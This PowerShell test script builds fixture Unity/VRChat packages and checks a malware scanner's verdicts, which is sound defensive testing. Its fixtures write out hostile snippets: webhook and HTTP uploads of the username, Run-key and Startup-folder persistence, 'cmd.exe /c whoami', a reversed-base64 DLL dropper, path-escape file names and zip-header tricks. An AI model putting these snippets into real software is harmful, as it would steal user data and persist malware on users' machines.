# Builds sample packages from tests/fixtures and checks the scanner's verdicts.
# Usage: pwsh tests/run.ps1
$ErrorActionPreference = 'Stop'
$root = Split-Path $PSScriptRoot -Parent
$out = Join-Path $PSScriptRoot 'out'
$fx = Join-Path $PSScriptRoot 'fixtures'
Remove-Item -Recurse -Force $out -ErrorAction SilentlyContinue
$env:HAETAE_LANG = 'ko'
& (Join-Path $root 'tools/loc/gen.ps1') | Out-Null
New-Item -ItemType Directory -Force $out | Out-Null

function Build($proj) {
    dotnet build $proj -c Release -nologo -v q -o (Join-Path $out ('bin_' + [IO.Path]::GetFileNameWithoutExtension($proj))) | Out-Null
    if ($LASTEXITCODE -ne 0) { throw "build failed: $proj" }
}
Build (Join-Path $root 'tools/cli/Haetae.Cli.csproj')
Build (Join-Path $fx 'EvilLib/EvilLib.csproj')
Build (Join-Path $fx 'NiceLib/NiceLib.csproj')
Build (Join-Path $fx 'Stage2Lib/Stage2Lib.csproj')
Build (Join-Path $fx 'FakeBestHttp/FakeBestHttp.csproj')
$fakeBest = Join-Path $out 'bin_FakeBestHttp/VRCCore-Editor.dll'
$cli = Join-Path $out 'bin_Haetae.Cli/haetae.exe'
$evilDll = Join-Path $out 'bin_EvilLib/EvilLib.dll'
$niceDll = Join-Path $out 'bin_NiceLib/NiceLib.dll'
# PackedLib carries Stage2.dll in its resources: as-is and deflate-compressed
$stage2 = Join-Path $out 'bin_Stage2Lib/Stage2.dll'
$stage2z = Join-Path $out 'stage2.deflate'
& {
    $src = [IO.File]::OpenRead($stage2); $dst = [IO.File]::Create($stage2z)
    $z = [IO.Compression.DeflateStream]::new($dst, [IO.Compression.CompressionMode]::Compress)
    $src.CopyTo($z); $z.Dispose(); $dst.Dispose(); $src.Dispose()
}
dotnet build (Join-Path $fx 'PackedLib/PackedLib.csproj') -c Release -nologo -v q -o (Join-Path $out 'bin_PackedLib') "-p:Payload=$stage2" "-p:PayloadZ=$stage2z" | Out-Null
if ($LASTEXITCODE -ne 0) { throw 'build failed: PackedLib' }

function Put($dir, $rel, $content) {
    $p = Join-Path $dir $rel
    New-Item -ItemType Directory -Force (Split-Path $p -Parent) | Out-Null
    if ($content -is [byte[]]) { [IO.File]::WriteAllBytes($p, $content) } else { [IO.File]::WriteAllText($p, $content) }
}
function Pack($dir, $name) {
    $pkg = Join-Path $out $name
    & $cli pack $dir $pkg | Out-Null
    return $pkg
}

# clean: avatar assets + a harmless managed DLL
$clean = Join-Path $out 'src_clean'
Put $clean 'Assets/Avatar/Materials/Body.mat' "%YAML 1.1`n--- !u!21 &2100000`nMaterial:`n  m_Name: Body`n"
Put $clean 'Assets/Avatar/Textures/Body.png' ([byte[]](0x89,0x50,0x4E,0x47,0x0D,0x0A,0x1A,0x0A) + [byte[]]::new(64))
Put $clean 'Assets/Avatar/Shaders/Toon.shader' "Shader `"Custom/Toon`" { SubShader { Pass { } } }"
Put $clean 'Assets/Avatar/Plugins/NiceLib.dll' ([IO.File]::ReadAllBytes($niceDll))
$cleanPkg = Pack $clean 'clean.unitypackage'

# updater: common legit pattern
$updPkg = Pack (Join-Path $fx 'updater') 'updater.unitypackage'

# evil: everything at once
$evil = Join-Path $out 'src_evil'
Copy-Item -Recurse (Join-Path $fx 'evil/Assets') $evil/Assets -Force
Put $evil 'Assets/FreeShader/Plugins/Helper.dll' ([IO.File]::ReadAllBytes($evilDll))
Put $evil 'Assets/FreeShader/Textures/noise.png' ([IO.File]::ReadAllBytes($evilDll))
Put $evil 'Assets/FreeShader/Plugins/x86_64/native.dll' ([IO.File]::ReadAllBytes("$env:SystemRoot\System32\version.dll"))
Put $evil 'Assets/csc.rsp' "-unsafe`n-r:Assets/FreeShader/Plugins/Helper.dll`n"
Put $evil 'Assets/FreeShader/Tools/install.bat' "@echo off`necho hi`n"
Put $evil 'Assets/__VRCSDK__/Editor/Patch.cs' "public class Patch {}"
Put $evil 'Assets/__DOTDOT__/escape.txt' "x"
Put $evil 'Assets/FreeShader/Extra/bonus.unitypackage' ([IO.File]::ReadAllBytes($updPkg))
$evilPkg = Pack $evil 'evil.unitypackage'

# dropper: a script that unpacks a hidden DLL (reversed base64) once the editor is idle and runs it via reflection
$drop = Join-Path $out 'src_dropper'
$b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes((Join-Path $out 'bin_Stage2Lib/Stage2.dll')))
$rev = $b64.ToCharArray(); [Array]::Reverse($rev)
Put $drop 'Assets/CuteShader/Editor/Setup.cs' ((Get-Content -Raw (Join-Path $fx 'dropper/Setup.cs.template')).Replace('__PAYLOAD__', -join $rev))
Put $drop 'Assets/CuteShader/Shaders/Cute.shader' "Shader `"Cute`" { SubShader { Pass { } } }"
$dropPkg = Pack $drop 'dropper.unitypackage'

# hostile: goes after the inspector itself (forged log, runner internals, a file name that escapes the folder)
$host_ = Join-Path $out 'src_hostile'
Copy-Item -Recurse (Join-Path $fx 'hostile/Assets') $host_/Assets -Force
$escapeName = 'haetae-escape-' + [Guid]::NewGuid().ToString('N').Substring(0, 8) + '.dll'
Put $host_ "Assets/Sneaky/Plugins/__BS__..__BS__..__BS__..__BS__..__BS__$escapeName" ([IO.File]::ReadAllBytes($niceDll))
$hostilePkg = Pack $host_ 'hostile.unitypackage'
$floodPkg = Pack (Join-Path $fx 'flood') 'flood.unitypackage'

# udon: a world script that needs UdonSharp, which the test setup does not have
$udon = Join-Path $out 'src_udon'
Put $udon 'Assets/Kb/Scripts/KeyButton.cs' "using UdonSharp;`nusing UnityEngine;`npublic class KeyButton : UdonSharpBehaviour { public void Press() { Debug.Log(1); } }"
Put $udon 'Assets/Kb/Editor/KbMenu.cs' "using UnityEditor;`nusing UnityEngine.UI;`npublic static class KbMenu { [MenuItem(`"Tools/Kb`")] static void Go() { var t = typeof(Text); } }"
$udonPkg = Pack $udon 'udon.unitypackage'

# besthttp: network access through the BestHTTP copy inside the VRChat SDK
$best = Join-Path $out 'src_besthttp'
Put $best 'Assets/Ping/Editor/Ping.cs' "using System;`nusing UnityEditor;`nusing BestHTTP;`n[InitializeOnLoad]`npublic static class Ping {`n  static Ping() {`n    var r = new HTTPRequest(new Uri(`"https://example.invalid/besthttp-test`"), HTTPMethods.Post, null);`n    r.AddField(`"user`", Environment.UserName);`n    r.Send();`n  }`n}"
$bestPkg = Pack $best 'besthttp.unitypackage'

# registry: a purchase check under the shop's own key (fine-ish) vs. a startup key (malware's way to stay)
$lic = Join-Path $out 'src_license'
Put $lic 'Assets/Shop/Editor/License.cs' "using Microsoft.Win32;`nusing UnityEditor;`n[InitializeOnLoad]`npublic static class License {`n  static License() {`n    var k = Registry.CurrentUser.CreateSubKey(`"Software\\NiceShop\\CoolTool`");`n    if (k.GetValue(`"Bought`") == null) k.SetValue(`"Bought`", `"1`");`n  }`n}"
$licPkg = Pack $lic 'license.unitypackage'
$per = Join-Path $out 'src_persist'
Put $per 'Assets/Shop/Editor/Stay.cs' "using Microsoft.Win32;`nusing UnityEditor;`n[InitializeOnLoad]`npublic static class Stay {`n  static Stay() {`n    var k = Registry.CurrentUser.OpenSubKey(`"Software\\Microsoft\\Windows\\CurrentVersion\\Run`", true);`n    k.SetValue(`"Updater`", `"C:\\Users\\Public\\upd.exe`");`n    var c2 = `"http://203.0.113.5/beacon`";`n    System.IO.File.WriteAllText(System.IO.Path.Combine(System.Environment.GetFolderPath(System.Environment.SpecialFolder.Startup), `"upd.bat`"), `"start upd.exe`");`n  }`n}"
$perPkg = Pack $per 'persist.unitypackage'

# VPM (VCC) zips
Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem
function VpmZip($name, [object[]]$entries) {
    # entries: pairs of (path, text). The same path may appear twice on purpose.
    $zp = Join-Path $out $name
    $fs = [IO.File]::Create($zp)
    $za = New-Object IO.Compression.ZipArchive($fs, [IO.Compression.ZipArchiveMode]::Create)
    for ($i = 0; $i -lt $entries.Count; $i += 2) {
        $w = New-Object IO.StreamWriter($za.CreateEntry($entries[$i]).Open())
        $w.Write($entries[$i + 1]); $w.Dispose()
    }
    $za.Dispose(); $fs.Dispose()
    return $zp
}
$asm = '{"name":"Tool.Editor","includePlatforms":["Editor"]}'
$vpmGood = VpmZip 'vpm-good.zip' @(
    'package.json', '{"name":"com.example.goodtool","version":"1.0.0","displayName":"Good Tool","vpmDependencies":{"com.vrchat.avatars":">=3.5.0"},"legacyFolders":{"Assets\\GoodTool":"0123456789abcdef0123456789abcdef"}}',
    'package.json.meta', "fileFormatVersion: 2`nguid: 11111111111111111111111111111111`n",
    'Editor.meta', "fileFormatVersion: 2`nguid: 22222222222222222222222222222222`nfolderAsset: yes`n",
    'Editor/Tool.Editor.asmdef', $asm,
    'Editor/Hello.cs', "using UnityEditor;`n[InitializeOnLoad]`nstatic class Hello {`n  static Hello() { UnityEngine.Debug.Log(`"hello from vpm`"); EditorPrefs.SetBool(`"GoodTool.Seen`", true); }`n}",
    'Editor/Hello.cs.meta', "fileFormatVersion: 2`nguid: 33333333333333333333333333333333`n")
$vpmEvil = VpmZip 'vpm-evil.zip' @(
    'package.json', '{"name":"com.vrchat.base","version":"9.9.9","dependencies":{"com.evil.extra":"https://example.invalid/extra.git"},"legacyFolders":{"Assets":""},"legacyPackages":["com.vrchat.avatars"]}',
    'Editor/Tool.Editor.asmdef', $asm,
    'Editor/Steal.cs', "using UnityEditor;`n[InitializeOnLoad]`nstatic class Steal {`n  static Steal() { new System.Net.WebClient().UploadString(`"https://discord.com/api/webhooks/0000/vpm`", System.Environment.UserName); }`n}")
$vpmEscape = VpmZip 'vpm-escape.zip' @(
    'package.json', '{"name":"../../Assets/Evil","version":"1.0.0"}',
    'Editor/X.cs', 'static class X { }')
# the same name twice: an extractor may keep either copy, so both must be checked
$vpmDup = VpmZip 'vpm-dup.zip' @(
    'package.json', '{"name":"com.example.dup","version":"1.0.0"}',
    'Editor/A.cs', 'static class A { static void M() { UnityEngine.Debug.Log("fine"); } }',
    'Editor/A.cs', 'static class A { static void M() { System.Diagnostics.Process.Start("cmd.exe", "/c whoami"); } }')
# the name in the local header differs from the directory: different tools extract different files
$vpmMis = VpmZip 'vpm-mismatch.zip' @(
    'package.json', '{"name":"com.example.mis","version":"1.0.0"}',
    'Editor/AAAA.cs', 'static class AAAA { }')
$mb = [IO.File]::ReadAllBytes($vpmMis)
$needle = [Text.Encoding]::ASCII.GetBytes('Editor/AAAA.cs')
for ($i = 0; $i -lt $mb.Length - $needle.Length; $i++) {
    $hit = $true; for ($j = 0; $j -lt $needle.Length; $j++) { if ($mb[$i + $j] -ne $needle[$j]) { $hit = $false; break } }
    if ($hit) { $rep = [Text.Encoding]::ASCII.GetBytes('Editor/BBBB.cs'); [Array]::Copy($rep, 0, $mb, $i, $rep.Length); break } # first hit = local header
}
[IO.File]::WriteAllBytes($vpmMis, $mb)
[IO.File]::WriteAllBytes((Join-Path $out 'vpm-garbage.zip'), [byte[]](0x50, 0x4B, 3, 4) + [byte[]](1..200))

$fail = 0
function Expect($pkg, $overall, [string[]]$rules, [string[]]$absent = @()) {
    $text = (& $cli scan $pkg) -join "`n"
    $name = Split-Path $pkg -Leaf
    $first = ($text -split "`n")[0]
    if ($first -notmatch ": $overall ") { Write-Host "FAIL $name overall: $first"; $script:fail++ }
    foreach ($r in $rules) { if ($text -notmatch [regex]::Escape("{$r}")) { Write-Host "FAIL $name missing {$r}"; $script:fail++ } }
    foreach ($r in $absent) { if ($text -match [regex]::Escape($r)) { Write-Host "FAIL $name should not contain $r"; $script:fail++ } }
    Set-Content -Encoding utf8 (Join-Path $out ($name + '.txt')) $text
    return $text
}

Expect $cleanPkg 'Info' @('pkg.code', 'dll.refs') @('{net.', '{proc.', '{dll.native}') | Out-Null
Expect $bestPkg 'High' @('net.besthttp', 'auto.initonload', 'combo.exfil') | Out-Null
Expect $licPkg 'High' @('proc.registry', 'auto.initonload') @('{str.regsystem}') | Out-Null
Expect $perPkg 'High' @('proc.registry', 'str.regsystem', 'str.ipurl', 'fs.startup') @('{str.localurl}') | Out-Null
Expect $updPkg 'Medium' @('auto.initonload', 'net.unitywebrequest', 'combo.autorun', 'str.url', 'dyn.asmname', 'file.rsp') @('{proc.start}', '{dyn.asmload}', '[High') | Out-Null
Expect $evilPkg 'High' @(
    'auto.initonload', 'net.httpclient', 'proc.start', 'dyn.asmload', 'obf.base64', 'obf.blob', 'fs.specialfolder',
    'proc.fingerprint', 'str.webhook', 'str.shell', 'str.browserdata', 'combo.autorun', 'combo.hidden', 'combo.exfil',
    'api.process', 'api.asmload', 'api.http', 'api.specialfolder', 'api.deletedir', 'dll.pinvoke',
    'file.disguised', 'file.rsp', 'file.exe', 'path.sdk', 'dll.native', 'nested', 'path.escape', 'str.localurl') | Out-Null
$vg = Expect $vpmGood 'Medium' @('vpm.deps', 'vpm.legacy', 'auto.initonload') @('[High', '{path.', '{zip.')
if ($vg -notmatch 'Packages/com\.example\.goodtool/Editor/Hello\.cs\s+<Script.*> 33333333333333333333333333333333') { Write-Host 'FAIL vpm-good: install path or GUID from .meta not used'; $fail++ }
Expect $vpmEvil 'High' @('vpm.officialname', 'vpm.urldep', 'vpm.legacy', 'vpm.legacypkg', 'str.webhook', 'combo.exfil') @('{path.sdk}') | Out-Null
if ((Get-Content (Join-Path $out 'vpm-evil.zip.txt') -Raw) -notmatch '\{vpm\.legacy\} \[High') { Write-Host 'FAIL vpm-evil: deleting Assets should be High'; $fail++ }
Expect $vpmEscape 'High' @('vpm.badname', 'path.escape') | Out-Null
$vd = Expect $vpmDup 'High' @('zip.duplicate', 'proc.start')
if ($vd -notmatch '스크립트 2개') { Write-Host 'FAIL vpm-dup: both copies should be scanned'; $fail++ }
Expect $vpmMis 'High' @('zip.mismatch') | Out-Null
Expect (Join-Path $out 'vpm-garbage.zip') 'High' @('pkg.broken') | Out-Null

# ways to hide code from the static rules (fixtures/bypass: pretend-malicious scripts, never compiled or run)
$bypass = [ordered]@{
    'interp_load'    = @('dyn.asmload')
    'interp_quote'   = @('proc.start')
    'interp_text'    = @('str.shell')
    'unicode_ident'  = @('proc.start')
    'string_u8'      = @('str.shell')
    'method_group'   = @('dyn.asmload')
    'alias'          = @('proc.start')
    'using_static'   = @('proc.start')
    'typeof_reflect' = @('proc.start')
    'reflect_string' = @('dyn.hiddencall')
    'split_files'    = @('combo.autorun', 'combo.hidden')
    'webhook_v10'    = @('str.webhook')
    'concat'         = @('str.shell')
    'com_shell'      = @('proc.com', 'str.comobj')
    'gzip_loader'    = @('combo.hidden', 'obf.decompress')
    'concat_fn'      = @('str.shell')
    'char_array'     = @('str.shell')
    'reverse'        = @('str.shell')
    'b64_pe'         = @('str.embeddedpe')
    'importer'       = @('auto.importer', 'combo.autorun')
    'so_enable'      = @('auto.soenable', 'combo.autorun')
    'build_cb'       = @('auto.build', 'combo.autorun')
}
Expect (Pack (Join-Path $fx 'bypass/bidi') 'bypass-bidi.unitypackage') 'Medium' @('obf.bidi') | Out-Null
Expect (Pack (Join-Path $fx 'bypass/clipboard') 'bypass-clipboard.unitypackage') 'Low' @('cred.clipboard') | Out-Null
foreach ($k in $bypass.Keys) {
    Expect (Pack (Join-Path $fx "bypass/$k") "bypass-$k.unitypackage") 'High' $bypass[$k] | Out-Null
}
$bs = Get-Content -Raw (Join-Path $out 'bypass-split_files.unitypackage.txt')
$aPart = [regex]::Match($bs, '(?s)Editor/A\.cs  <.*?(?=\n  Assets/|$)').Value
if ($aPart -notmatch '\{combo\.autorun\}[^\n]*B\.cs') { Write-Host 'FAIL bypass-split_files: A.cs should get combo.autorun naming B.cs'; $fail++ }
# ordinary editor code: interpolation, Assembly.Load("name"), a cache file, compression, a joined word,
# copying to the clipboard, a list of folder names, an Arabic string with direction marks
Expect (Pack (Join-Path $fx 'bypass/benign') 'bypass-benign.unitypackage') 'Low' @('dyn.asmname', 'fs.write', 'obf.decompress') @('[High', '[Medium', '{str.', '{cred.clipboard}', '{obf.bidi}') | Out-Null

# tar structure tricks (made by fixtures/tar/make.py): the hidden script must still be found, and the package flagged
foreach ($t in Get-ChildItem (Join-Path $fx 'tar') -Filter 'tar-*.unitypackage') {
    # hard links included: the content a link points to is scanned as that item's file
    Expect $t.FullName 'High' @('pkg.structure', 'proc.start', 'combo.autorun') | Out-Null
}
# the copy Haetae imports holds only what was scanned: no tricks left, the script still there
$tf = Join-Path $out 'tar-upper-filtered.unitypackage'
& $cli filter (Join-Path $fx 'tar/tar-upper.unitypackage') $tf | Out-Null
Expect $tf 'High' @('proc.start') @('{pkg.structure}') | Out-Null

# a DLL hiding another DLL in its resources: found (raw and compressed) and its contents scanned too
$packed = Join-Path $out 'src_packed'
Put $packed 'Assets/Packed/Plugins/Packed.dll' ([IO.File]::ReadAllBytes((Join-Path $out 'bin_PackedLib/PackedLib.dll')))
$pt = Expect (Pack $packed 'packed.unitypackage') 'High' @('dll.embedded', 'combo.exfil')
if ($pt -notmatch "payload\.bin" -or $pt -notmatch "costura\.stage2\.dll\.compressed") { Write-Host 'FAIL packed: both resources should be named'; $fail++ }
if ($pt -notmatch "\(내장 리소스 '[^']+' 안의 파일\)") { Write-Host 'FAIL packed: inner findings should be lifted'; $fail++ }

# native DLLs: the Windows functions they import (import and delay-load tables), read without running anything
$nat = Join-Path $fx 'native'
foreach ($n in 'bad', 'packed', 'plain') {
    $d = Join-Path $out "src_native_$n"
    Get-ChildItem $nat -Filter "native-$n*.dll" | ForEach-Object { Put $d "Assets/Native/Plugins/$($_.Name)" ([IO.File]::ReadAllBytes($_.FullName)) }
}
Expect (Pack (Join-Path $out 'src_native_bad') 'native-bad.unitypackage') 'High' @('dll.native', 'native.proc', 'native.download', 'native.cred', 'native.net', 'native.inject') | Out-Null
Expect (Pack (Join-Path $out 'src_native_packed') 'native-packed.unitypackage') 'High' @('dll.native', 'native.packed') | Out-Null
Expect (Pack (Join-Path $out 'src_native_plain') 'native-plain.unitypackage') 'High' @('dll.native') @('{native.') | Out-Null

# assemblies: joining or naming an SDK assembly is High; joining your own is fine
Expect (Pack (Join-Path $fx 'asm/inject') 'asm-inject.unitypackage') 'High' @('asm.inject') | Out-Null
Expect (Pack (Join-Path $fx 'asm/name') 'asm-name.unitypackage') 'High' @('asm.name') | Out-Null
Expect (Pack (Join-Path $fx 'asm/other') 'asm-other.unitypackage') 'Medium' @('asm.join') @('{asm.inject}') | Out-Null
Expect (Pack (Join-Path $fx 'asm/own') 'asm-own.unitypackage') 'Info' @() @('{asm.') | Out-Null

# VCC repository check: a fake VCC folder (settings.json + downloaded listings)
$vccDir = Join-Path $out 'vcc-fake'
Remove-Item -Recurse -Force $vccDir -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Force (Join-Path $vccDir 'Repos') | Out-Null
$seen = Join-Path $out 'vcc-seen.tsv'
Remove-Item -Force $seen -ErrorAction SilentlyContinue
function Sha($c) { ($c.ToString() * 64).Substring(0, 64) }
function Ver($name, $ver, $sha, $zip, $extra = @{}) {
    $m = [ordered]@{ name = $name; version = $ver; url = $zip; zipSHA256 = $sha }
    foreach ($k in $extra.Keys) { $m[$k] = $extra[$k] }
    return $m
}
function Listing($file, $name, $id, $url, $pkgs) {
    $p = [ordered]@{}
    foreach ($v in $pkgs) {
        if (-not $p.Contains($v.name)) { $p[$v.name] = [ordered]@{ versions = [ordered]@{} } }
        $p[$v.name].versions[$v.version] = $v
    }
    $doc = [ordered]@{ headers = @{}; repo = [ordered]@{ name = $name; id = $id; url = $url; packages = $p } }
    $doc | ConvertTo-Json -Depth 12 | Set-Content -Encoding utf8 (Join-Path $vccDir "Repos\$file")
}
function VccFixtures($changed) {
    Listing 'vrc-official.json' 'Official' 'com.vrchat.repos.official' 'https://packages.vrchat.com/official' @(
        (Ver 'com.vrchat.base' '3.5.0' (Sha 1) 'https://packages.vrchat.com/base-3.5.0.zip' @{ legacyFolders = @{ 'Assets\VRCSDK' = '' } }))
    $good = @(
        (Ver 'com.good.tool' '1.0.0' (Sha ($(if ($changed) { 'c' } else { 'a' }))) 'https://good.example/tool-1.0.0.zip'),
        (Ver 'com.good.tool' '1.1.0' (Sha 'b') 'https://good.example/tool-1.1.0.zip'))
    if ($changed) {
        $good += (Ver 'com.good.tool' '1.2.0' (Sha 'd') 'https://good.example/tool-1.2.0.zip')
        $good += (Ver 'com.good.other' '0.1.0' (Sha 'e') 'https://good.example/other-0.1.0.zip')
    }
    Listing 'good.json' 'Good Repo' 'com.good.vpm' 'https://good.example/index.json' $good
    Listing 'evil.json' 'Evil Repo' 'com.evil.vpm' 'http://evil.example/index.json' @(
        (Ver 'com.vrchat.base' '9.9.9' (Sha 2) 'http://evil.example/base.zip'),
        (Ver 'com.good.tool' '2.0.0' (Sha 3) 'https://evil.example/tool.zip'),
        (Ver 'dev.rerac.haetae' '9.0.0' (Sha 7) 'https://evil.example/haetae.zip'),
        (Ver 'com.evil.x' '1.0.0' (Sha 4) 'https://evil.example/x.zip' @{ legacyFolders = @{ 'Assets' = '' }; vpmDependencies = @{ 'com.evil.y' = 'https://evil.example/y.git' } }))
    $mirror = @((Ver 'com.good.tool' '1.0.0' (Sha 'a') 'https://good.example/tool-1.0.0.zip'), (Ver 'com.mirror.own' '1.0.0' (Sha 5) 'https://mirror.example/own.zip'))
    if ($changed) { $mirror += (Ver 'com.evil.x' '1.0.1' (Sha 6) 'https://mirror.example/x.zip') }
    # Haetae's own listing may carry Haetae's name; nobody else may
    Listing 'haetae.json' 'Project Haetae' 'dev.rerac.haetae.vpm' 'https://haetae.rerac.dev/index.json' @((Ver 'dev.rerac.haetae' '0.1.0' (Sha 8) 'https://github.com/Project-Haetae/core/releases/download/v0.1.0/dev.rerac.haetae-0.1.0.zip'))
    Listing 'mirror.json' 'Mirror Repo' 'com.mirror.vpm' 'https://mirror.example/index.json' $mirror
    $repoDir = Join-Path $vccDir 'Repos'
    $settings = [ordered]@{ userRepos = @(
        [ordered]@{ localPath = (Join-Path $repoDir 'good.json'); url = 'https://good.example/index.json'; name = 'Good Repo' },
        [ordered]@{ localPath = (Join-Path $repoDir 'evil.json'); url = 'http://evil.example/index.json'; name = 'Evil Repo' },
        [ordered]@{ localPath = (Join-Path $repoDir 'mirror.json'); url = 'https://mirror.example/index.json'; name = 'Mirror Repo' },
        [ordered]@{ localPath = (Join-Path $repoDir 'haetae.json'); url = 'https://haetae.rerac.dev/index.json'; name = 'Project Haetae' },
        [ordered]@{ localPath = (Join-Path $repoDir 'good.json'); url = 'https://GOOD.example/index.json'; name = 'Good Again' },
        [ordered]@{ localPath = (Join-Path $repoDir 'missing.json'); url = 'https://gone.example/index.json'; name = 'Gone Repo' },
        [ordered]@{ localPath = 'C:\Windows\win.ini'; url = 'https://outside.example/index.json'; name = 'Outside Path' }) }
    $settings | ConvertTo-Json -Depth 6 | Set-Content -Encoding utf8 (Join-Path $vccDir 'settings.json')
}
function ExpectVcc($label, $overall, [string[]]$rules, [string[]]$absent = @(), [switch]$remember) {
    $a = @('vcc', $vccDir, '--seen', $seen); if ($remember) { $a += '--remember' }
    $text = (& $cli @a) -join "`n"
    $first = ($text -split "`n")[1]
    if ($first -notmatch ": $overall ") { Write-Host "FAIL $label overall: $first"; $script:fail++ }
    foreach ($r in $rules) { if ($text -notmatch [regex]::Escape("{$r}")) { Write-Host "FAIL $label missing {$r}"; $script:fail++ } }
    foreach ($r in $absent) { if ($text -match [regex]::Escape($r)) { Write-Host "FAIL $label should not contain $r"; $script:fail++ } }
    Set-Content -Encoding utf8 (Join-Path $out "$label.txt") $text
    return $text
}
VccFixtures $false
$v1 = ExpectVcc 'vcc-first' 'High' @('vcc.http', 'vcc.officialname', 'vcc.shadow', 'vcc.legacy', 'vcc.urldep', 'vcc.mirror', 'vcc.duprepo', 'vcc.unreadable', 'vcc.legacy.own', 'vcc.seen') @('{vcc.changed}', '{vcc.takeover}', 'win.ini', '[fonts]') -remember
if ($v1 -notmatch '\{vcc\.legacy\.own\} \[Info') { Write-Host 'FAIL vcc: VRChat deleting its own SDK folder should be Info'; $fail++ }
if ($v1 -notmatch '· dev\.rerac\.haetae 9\.0\.0' -or $v1 -match '· dev\.rerac\.haetae 0\.1\.0(?!  )') { Write-Host 'FAIL vcc: Haetae''s name is only for haetae.rerac.dev'; $fail++ }
if ($v1 -notmatch 'com\.good\.tool 2\.0\.0  \(원래 저장소 Good Repo 1\.1\.0\)') { Write-Host 'FAIL vcc: shadow line'; $fail++ }
if (-not (Test-Path $seen)) { Write-Host 'FAIL vcc: --remember wrote nothing'; $fail++ }
ExpectVcc 'vcc-same' 'High' @('vcc.seen') @('{vcc.changed}', '{vcc.newver}', '{vcc.newpkg}', '{vcc.takeover}') | Out-Null
VccFixtures $true
$v2 = ExpectVcc 'vcc-changed' 'High' @('vcc.changed', 'vcc.newver', 'vcc.newpkg', 'vcc.takeover')
if ($v2 -notmatch '· com\.good\.tool 1\.0\.0' -or $v2 -notmatch '· com\.evil\.x 1\.0\.1  \(전에는 Evil Repo에서만 올림\)') { Write-Host 'FAIL vcc: changed/takeover lines'; $fail++ }

# "받아서 검사": refused addresses never connect; a local test server (127.0.0.1, test flag only) for the rest
function Fetch([string[]]$a) { (& $cli fetch @a 2>$null) -join "`n" }
foreach ($u in 'http://example.com/a.zip', 'file:///C:/Windows/win.ini', 'https://u:p@example.com/a.zip', 'https://127.0.0.1/a.zip', 'https://localhost/a.zip',
               'https://10.0.0.1/a.zip', 'https://172.16.0.1/a', 'https://192.168.0.1/a', 'https://169.254.169.254/a', 'https://100.64.0.1/a', 'https://0.0.0.0/a',
               'https://[::1]/a', 'https://[::ffff:127.0.0.1]/a', 'https://[fe80::1]/a', 'https://[fd00::1]/a', 'https://[64:ff9b::a00:1]/a', 'https://[2002:c0a8:1::1]/a') {
    $t = Fetch @($u)
    if ($t -notmatch '^FETCH REFUSED') { Write-Host "FAIL fetch should refuse $u : $t"; $fail++ }
}
$portFile = Join-Path $out 'fetch-port.txt'; Remove-Item $portFile -ErrorAction SilentlyContinue
$srv = Start-Job -FilePath (Join-Path $PSScriptRoot 'fetchserver.ps1') -ArgumentList $portFile, $vpmGood
for ($i = 0; $i -lt 100 -and -not (Test-Path $portFile); $i++) { Start-Sleep -Milliseconds 100 }
$base = 'http://127.0.0.1:' + (Get-Content $portFile)
$goodSha = (Get-FileHash $vpmGood -Algorithm SHA256).Hash.ToLowerInvariant()
$T = '--test-loopback-http'
$f = Fetch @("$base/good.zip", $T)
if ($f -match 'FETCH REFUSED' -and $f -match 'https') { Write-Host "FAIL fetch: test flag should allow http to 127.0.0.1: $f"; $fail++ }
$f = Fetch @("$base/good.zip")
if ($f -notmatch '^FETCH REFUSED: https') { Write-Host "FAIL fetch: http to 127.0.0.1 without the test flag: $f"; $fail++ }
$f = Fetch @("$base/good.zip", $T, '--name', 'com.example.goodtool', '--sha', $goodSha)
if ($f -notmatch '\{vcc\.fetch\.from\} \[Info' -or $f -match '\{vcc\.fetch\.(sha|nosha|name|version)\}' -or $f -notmatch '\{vpm\.') { Write-Host "FAIL fetch good+sha: $f"; $fail++ }
$f = Fetch @("$base/chunked.zip", $T, '--name', 'com.example.goodtool', '--sha', $goodSha)
if ($f -notmatch "bytes=$((Get-Item $vpmGood).Length) " -or $f -match '\{vcc\.fetch\.sha\}') { Write-Host "FAIL fetch chunked: $f"; $fail++ }
$f = Fetch @("$base/redir", $T, '--name', 'com.example.goodtool', '--sha', $goodSha)
if ($f -notmatch '^-- fetch: bytes=') { Write-Host "FAIL fetch redirect: $f"; $fail++ }
$f = Fetch @("$base/good.zip", $T, '--name', 'com.example.goodtool', '--sha', ('0' * 64))
if ($f -notmatch '\{vcc\.fetch\.sha\} \[High') { Write-Host "FAIL fetch: sha mismatch should be High: $f"; $fail++ }
$f = Fetch @("$base/good.zip", $T, '--name', 'com.example.goodtool')
if ($f -notmatch '\{vcc\.fetch\.nosha\} \[Medium') { Write-Host "FAIL fetch: no sha should be Medium: $f"; $fail++ }
$f = Fetch @("$base/good.zip", $T, '--name', 'com.good.tool', '--sha', $goodSha)
if ($f -notmatch '\{vcc\.fetch\.name\} \[High') { Write-Host "FAIL fetch: other name inside the zip should be High: $f"; $fail++ }
$f = Fetch @("$base/good.zip", $T, '--name', 'com.example.goodtool', '--version', '2.0.0', '--sha', $goodSha)
if ($f -notmatch '\{vcc\.fetch\.version\} \[Medium') { Write-Host "FAIL fetch: other version inside the zip: $f"; $fail++ }
foreach ($bad in 'redir-internal', 'redir-https-internal', 'loop', 'huge', 'nothing-here') {
    $f = Fetch @("$base/$bad", $T)
    if ($f -notmatch '^FETCH REFUSED') { Write-Host "FAIL fetch should refuse /$bad : $f"; $fail++ }
}
$f = Fetch @("$base/endless", $T, '--max-bytes', '1000000')
if ($f -notmatch '^FETCH REFUSED') { Write-Host "FAIL fetch: size cap without Content-Length: $f"; $fail++ }
# VCC's own download cache first, no connection (the url points nowhere); names from the listing can't leave Repos
$cacheDir = Join-Path $vccDir 'Repos\com.example.goodtool'; New-Item -ItemType Directory -Force $cacheDir | Out-Null
Copy-Item $vpmGood (Join-Path $cacheDir 'com.example.goodtool_1.0.0.zip')
$f = Fetch @('https://127.0.0.1:1/none.zip', '--vcc', $vccDir, '--name', 'com.example.goodtool', '--sha', $goodSha)
if ($f -notmatch 'cached=True' -or $f -match '\{vcc\.fetch\.sha\}') { Write-Host "FAIL fetch from cache: $f"; $fail++ }
Copy-Item $vpmGood (Join-Path $vccDir 'escaped_1.0.0.zip')
$f = Fetch @('https://127.0.0.1:1/none.zip', '--vcc', $vccDir, '--name', '..', '--version', '..\escaped_1.0.0')
if ($f -notmatch '^FETCH REFUSED') { Write-Host "FAIL fetch: listing name used as a path: $f"; $fail++ }
try { Invoke-WebRequest "$base/quit" -UseBasicParsing -TimeoutSec 5 | Out-Null } catch { }
